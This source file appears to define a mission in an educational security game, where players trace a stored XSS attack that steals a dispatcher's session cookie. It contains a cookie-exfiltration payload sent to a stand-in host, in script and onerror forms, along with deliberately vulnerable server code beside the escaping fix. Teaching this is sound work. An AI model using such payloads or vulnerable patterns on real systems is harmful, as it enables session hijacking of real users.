import { zaton } from '../cities/zaton';
import { cookies, html, json, notFound, type Res } from '../net/http';
import type { Mission } from '../missions/types';
import { axisOf, form, found, need, nightOf, shut, turnLight, UA, visitor } from './people';
import { logged, seconds, type Stage } from './stage';
import type { Visitor } from './types';

const DESK = 'http://desk.zaton.test';
const mira = visitor('10.0.4.17', UA.desk, 'mira');
const yan = visitor('10.0.4.22', UA.phone, 'yan');
/** The same phone in the street. */
const yanOut = visitor('100.64.8.91', UA.phone, 'yan');
const thief = visitor('192.0.2.60', UA.script, 'thief');
const NAMES: Record<string, string> = { '7f3a': 'mira', c41e: 'yan' };

const route = ['W1', 'M-07', 'M-08', 'M-14', 'M-15', 'M-21', 'M-27', 'S2'];

const as = (sid: string) => ({ cookie: `sid=${sid}` });
const post = (s: Stage, who: Visitor, text: string, tag?: string) =>
  s.send(who, 'POST', `${DESK}/message`, { body: new URLSearchParams({ text }).toString(), tag });
const turn = (s: Stage, who: Visitor, sid: string, id: string, phase: string, tag?: string) =>
  s.send(who, 'POST', `${DESK}/phase`, { headers: as(sid), body: `signal=${id}&phase=${phase}`, tag });

/** Opens the board of messages in a browser, which does whatever the page tells it. Returns what left for outside. */
function read(s: Stage, who: Visitor, sid: string, tag?: string): string[] {
  const page = s.send(who, 'GET', `${DESK}/messages`, { headers: as(sid), tag });
  const sent: string[] = [];
  const scripts = [...page.body.matchAll(/<script>([\s\S]*?)<\/script>|<\w+[^>]*\son\w+="([^"]*)"/g)].map((m) => m[1] ?? m[2]);
  for (const js of scripts) {
    const url = /img\.src='([^']+)'\s*\+\s*document\.cookie/.exec(js)?.[1];
    // A browser hides such a cookie from scripts.
    if (url) sent.push(url + (page.headers['x-cookie-flags']?.includes('HttpOnly') ? '' : `sid%3D${sid}`));
    const press = /press\('(M-\d\d)','(NS|EW)'\)/.exec(js);
    if (press) turn(s, who, sid, press[1], press[2]);
  }
  for (const url of sent) s.as(tag ?? who.tag, () => s.log('out', `${who.ip} GET ${url}`, decodeURIComponent(url)));
  return sent;
}

const BAIT = '02:08:20';
const STEAL = "img.src='http://stat-img.test/p.gif?c='+document.cookie";
/** Leaves a message, waits until Mira reads it and uses what comes back. */
const steal = (wrap: (js: string) => string) => (s: Stage) => {
  post(s, thief, `Lamp is broken at M-08 ${wrap(STEAL)}`);
  const sid = /sid%3D(\w+)/.exec(read(s, mira, '7f3a').join())?.[1];
  return sid ? (id: string, axis: string) => void turn(s, thief, sid, id, axis) : false;
};
const script = (js: string) => `<script>${js}</script>`;
const image = (js: string) => `<img src=x onerror="${js}">`;

export const twins: Mission = {
  id: 'twins',
  title: { en: 'Two Miras', ru: 'Две Миры' },
  weakness: { name: { en: 'Stored cross-site scripting (XSS)', ru: 'Хранимый межсайтовый скриптинг (XSS)' }, cwe: 79 },
  brief: {
    en: 'For ten minutes dispatcher Mira was in two places at once: at her desk, drinking tea, and somewhere else, switching the lights of Zaton. Nobody knows her password, and nobody has signed in with it.',
    ru: 'Десять минут диспетчер Мира была в двух местах сразу: за своим столом с чаем и где-то ещё, переключая светофоры Затона. Её пароля никто не знает, и никто с ним не входил.',
  },
  known: [
    { en: 'Web server: {{sid}} is the session, the pass a browser shows instead of a password', ru: 'Веб-сервер: {{sid}} — это сессия, пропуск, который браузер показывает вместо пароля' },
    { en: 'Outgoing: what the browsers of the dispatchers load from outside', ru: 'Наружу: что браузеры диспетчеров загружают из интернета' },
    { en: 'Messages: anybody in town may write to the dispatchers', ru: 'Сообщения: диспетчерам может написать любой житель' },
  ],
  hints: [
    {
      en: 'Mira’s session is {{sid=7f3a}}. She always sits at 10.0.4.17, so take that away: {{sid=7f3a -10.0.4.17}}',
      ru: 'Сессия Миры — {{sid=7f3a}}. Она всегда сидит на 10.0.4.17, его и убери: {{sid=7f3a -10.0.4.17}}',
      done: found(1),
    },
    {
      en: 'Her pass must have left the building. In the outgoing log look for it by name: {{7f3a}}',
      ru: 'Пропуск должен был как-то выйти из здания. Поищи его в журнале «Наружу»: {{7f3a}}',
      done: found(2),
    },
    {
      en: 'Her browser did that on its own, right after she had opened the messages. Which message is not just text? {{img}}',
      ru: 'Браузер сделал это сам, сразу после того, как она открыла сообщения. Какое из них не просто текст? {{img}}',
      done: found(3),
    },
    {
      en: 'Cutting out one tag leaves a hundred others. If the page shows < as a character and not as the start of a tag, there is nothing left to run.',
      ru: 'Вырежешь один тег, останется ещё сотня. Если страница показывает < как символ, а не как начало тега, запускать будет нечего.',
      done: shut,
    },
  ],
  site: nightOf(zaton),
  route,
  from: { kind: 'warehouse', name: { en: 'Boat store', ru: 'Лодочный склад' } },
  to: { kind: 'market', name: { en: 'Market', ru: 'Рынок' } },
  seed: 11,
  lesson: {
    en: 'A stolen session looks like its owner, only the address and the device give it away. But a new address alone proves nothing, people walk around with phones. The cause lies further back: a message was shown as part of the page. Escape text where it is put into the page. HttpOnly is worth having too, but only as a second lock: a script in the page does not need to take the pass away, it can press the buttons right there.',
    ru: 'Украденная сессия выглядит как хозяйка, выдают её только адрес и устройство. Но один новый адрес ничего не доказывает: люди ходят с телефонами. Причина лежит раньше: сообщение показали как часть страницы. Экранируй текст там, где вставляешь его в страницу. HttpOnly тоже полезен, но лишь как второй замок: скрипту на странице не обязательно уносить пропуск, он может нажать кнопки прямо на месте.',
  },
  create: () => ({ hosts: {} }),
  case: {
    level: 2,
    logs: [
      { id: 'access', name: { en: 'Web server', ru: 'Веб-сервер' } },
      { id: 'out', name: { en: 'Outgoing', ru: 'Наружу' } },
      { id: 'chat', name: { en: 'Messages', ru: 'Сообщения' } },
    ],
    questions: [
      {
        ask: { en: 'Where does the second Mira show up for the first time?', ru: 'Где вторая Мира появляется впервые?' },
        log: 'access',
        right: ['first'],
        wrong: {
          yan: {
            en: 'Yan walks around with his phone: the address jumps between Wi-Fi and the mobile network, the device stays the same. Open the line.',
            ru: 'Ян ходит с телефоном: адрес прыгает между Wi-Fi и мобильной сетью, а устройство то же. Раскрой строку.',
          },
          mira: { en: 'The real Mira, at her own desk.', ru: 'Настоящая Мира, за своим столом.' },
          leak: { en: 'The real Mira, at her own desk.', ru: 'Настоящая Мира, за своим столом.' },
          more: { en: 'The second Mira, but she came earlier.', ru: 'Это вторая Мира, но пришла она раньше.' },
          town: { en: 'A visitor without any session.', ru: 'Житель города, у него вообще нет сессии.' },
          bait: { en: 'Interesting, but there is no session here yet.', ru: 'Интересно, но сессии тут ещё нет.' },
        },
        told: { en: 'her session is used from another address and another program', ru: 'её сессией пользуются с другого адреса и из другой программы' },
      },
      {
        ask: { en: 'How did the session leave the building?', ru: 'Как сессия ушла из здания?' },
        log: 'out',
        right: ['leak'],
        wrong: {
          web: { en: 'An ordinary page from outside, nothing of ours in the address.', ru: 'Обычная страница снаружи, ничего нашего в адресе нет.' },
        },
        told: { en: 'her own browser carried it out in the address of a picture', ru: 'её собственный браузер вынес её в адресе картинки' },
      },
      {
        ask: { en: 'What made her browser do that?', ru: 'Что заставило её браузер это сделать?' },
        log: 'chat',
        right: ['bait'],
        wrong: {
          town: { en: 'Just a message. Characters like < and > do no harm by themselves.', ru: 'Просто сообщение. Сами по себе значки < и > безвредны.' },
        },
        told: { en: 'a message with a script inside', ru: 'сообщение со скриптом внутри' },
      },
    ],
    file: 'messages.js',
    code: [
      `app.post('/login', (req, res) => {
  const sid = open(check(req.body))`,
      {
        id: 'cookie',
        variants: [
          { code: "  res.cookie('sid', sid)", why: { en: 'Scripts in the page can read the session.', ru: 'Скрипты на странице могут прочитать сессию.' } },
          {
            code: "  res.cookie('sid', sid, { httpOnly: true })",
            why: { en: 'The session cannot be carried out. But a script in the page acts as Mira without it.', ru: 'Унести сессию нельзя. Но скрипт на странице и без того действует от имени Миры.' },
          },
        ],
      },
      `})

app.get('/messages', (req, res) => {`,
      {
        id: 'session',
        variants: [
          { code: '  const me = sessions[req.cookies.sid]', why: { en: 'The session is good from any address, and with phones around it has to be.', ru: 'Сессия годится с любого адреса, и при живых телефонах иначе нельзя.' } },
          {
            code: `  const me = sessions[req.cookies.sid]
  if (me.ip !== req.ip) return res.status(401).end()`,
            why: { en: 'Yan left the building and was signed out. And a script in Mira’s own browser has the right address anyway.', ru: 'Ян вышел из здания, и его выкинуло. А у скрипта в браузере самой Миры адрес и так правильный.' },
          },
        ],
      },
      {
        id: 'show',
        variants: [
          { code: "  res.send(all.map((m) => '<p>' + m.text + '</p>').join(''))", why: { en: 'A message becomes part of the page, tags included.', ru: 'Сообщение становится частью страницы вместе с тегами.' } },
          {
            code: `  const clean = (t) => t.replace(/<script>/g, '')
  res.send(all.map((m) => '<p>' + clean(m.text) + '</p>').join(''))`,
            why: { en: 'A picture with onerror needs no script tag.', ru: 'Картинке с onerror тег script не нужен.' },
          },
          {
            code: `  const safe = (t) => t.replaceAll('&', '&amp;').replaceAll('<', '&lt;')
  res.send(all.map((m) => '<p>' + safe(m.text) + '</p>').join(''))`,
            why: { en: 'Everybody reads the message exactly as it was written, and the browser runs none of it.', ru: 'Все читают сообщение ровно таким, как его написали, а браузер ничего из него не запускает.' },
          },
        ],
      },
      '})',
    ],
    check: {
      kind: 'bounty',
      text: {
        en: 'Zaton promises a month of free ferries to whoever becomes Mira’s double once more. The notice has been up since the morning, and there are takers.',
        ru: 'Затон обещает месяц бесплатных паромов тому, кто ещё раз станет двойником Миры. Объявление висит с утра, желающие есть.',
      },
    },
    waves: [
      { name: { en: 'The same message', ru: 'То же сообщение' }, run: steal(image) },
      { name: { en: 'With a script tag', ru: 'С тегом script' }, run: steal(script) },
      {
        name: { en: 'A script that presses the buttons in Mira’s browser', ru: 'Скрипт, который жмёт кнопки прямо в браузере Миры' },
        run: (s) => (id, axis) => {
          post(s, thief, `Thank you ${image(`press('${id}','${axis}')`)}`);
          read(s, mira, '7f3a');
        },
      },
    ],
    guests: [
      {
        name: { en: 'Mira reads the messages and switches M-20', ru: 'Мира читает сообщения и переключает M-20' },
        works: (s) => (read(s, mira, '7f3a'), turn(s, mira, '7f3a', 'M-20', 'NS').status === 200),
        broken: { en: 'her desk does not let her in', ru: 'её не пускает собственный пульт' },
      },
      {
        name: { en: 'Yan goes outside with his phone', ru: 'Ян выходит с телефоном на улицу' },
        works: (s) => turn(s, yan, 'c41e', 'M-20', 'NS').status === 200 && turn(s, yanOut, 'c41e', 'M-20', 'EW').status === 200,
        broken: { en: 'in the mobile network he is signed out', ru: 'в мобильной сети его выкидывает' },
      },
      {
        name: { en: 'A citizen writes: queue M-12 < M-13, love you <3', ru: 'Житель пишет: очередь M-12 < M-13, люблю вас <3' },
        works: (s) => {
          const line = 'queue M-12 < M-13, love you <3';
          post(s, visitor('198.51.100.5', UA.phone, 'town'), line);
          const page = s.send(mira, 'GET', `${DESK}/messages`, { headers: as('7f3a') });
          return page.body.replaceAll('&lt;', '<').replaceAll('&amp;', '&').includes(line);
        },
        broken: { en: 'the message arrives crippled', ru: 'сообщение приходит изуродованным' },
      },
    ],
    hosts: (patch, s) => {
      const messages: string[] = [];
      const seen: Record<string, string> = { '7f3a': mira.ip, c41e: yan.ip };
      const show = [(t: string) => t, (t: string) => t.replace(/<script>/g, ''), (t: string) => t.replaceAll('&', '&amp;').replaceAll('<', '&lt;')][patch.show ?? 0];
      return {
        'desk.zaton.test': logged(
          s,
          'access',
          (req, ctx): Res => {
            const body = form(req);
            if (req.path === '/message') {
              messages.push(String(body.text ?? ''));
              s.log('chat', `#${messages.length} ${req.ip}: ${body.text}`);
              return json(200, { thanks: true });
            }
            const sid = cookies(req).sid ?? '';
            if (!Object.hasOwn(NAMES, sid)) return need('a login');
            if (patch.session === 1 && seen[sid] !== req.ip) return need('a login from this address');
            if (req.path === '/messages') {
              const flags = patch.cookie === 1 ? { 'x-cookie-flags': 'HttpOnly' } : {};
              return html(200, messages.map((m) => `<p>${show(m)}</p>`).join('\n'), flags);
            }
            if (req.path === '/phase') return turnLight(s, ctx, NAMES[sid], body.signal, body.phase);
            return req.path === '/' ? html(200, '<h1>Desk of Zaton</h1>') : notFound();
          },
          (req) => (cookies(req).sid ? `sid=${cookies(req).sid} ` : ''),
        ),
      };
    },
    evening(s) {
      const town: [string, string][] = [
        ['01:24:10', 'Good night to those on duty!'],
        ['01:39:52', 'The queue at M-12 is longer than at M-13. M-12 > M-13, believe me'],
        ['01:51:30', 'love you <3'],
        ['02:02:18', 'When will they repair the lamp at M-08?'],
        ['02:19:45', 'Green is too short for old people at M-21'],
        ['02:31:07', 'a < b is what my son writes on the walls'],
      ];
      town.forEach(([time, text], i) => s.at(time, () => post(s, visitor(`198.51.100.${20 + i * 7}`, i % 2 ? UA.desk : UA.phone, 'town'), text)));
      s.every('01:20:00', '02:45:00', 210, () => read(s, mira, '7f3a', s.now > seconds(BAIT) ? 'leak' : 'mira'), 10);
      s.every('01:22:00', '02:45:00', 260, (i) => turn(s, mira, '7f3a', s.pick(s.ids), axisOf(i)));
      s.every('01:21:00', '02:45:00', 175, (i) => {
        const who = Math.floor(i / 4) % 2 ? yanOut : yan;
        if (i % 3) turn(s, who, 'c41e', s.pick(s.ids), axisOf(i));
        else s.send(who, 'GET', `${DESK}/`, { headers: as('c41e') });
      });
      const pages = ['http://weather.test/zaton', 'http://news.test/front', 'http://tiles.map.test/11/1204.png', 'http://weather.test/icon.gif?c=rain', 'http://radio.test/stream'];
      s.every('01:20:30', '02:45:00', 110, () => {
        const who = s.pick([mira, yan]);
        s.as('web', () => s.log('out', `${who.ip} GET ${s.pick(pages)}`));
      });
      s.at(BAIT, () => post(s, thief, `Lamp is broken at M-08 ${image(STEAL)}`, 'bait'));
      s.at('02:12:02', () => s.send(thief, 'GET', `${DESK}/`, { headers: as('7f3a'), tag: 'first' }));
      route.slice(1, -1).forEach((id, k) => s.at(`02:16:${String(9 + k * 6).padStart(2, '0')}`, () => turn(s, thief, '7f3a', id, k % 2 ? 'NS' : 'EW', 'more')));
    },
  },
};
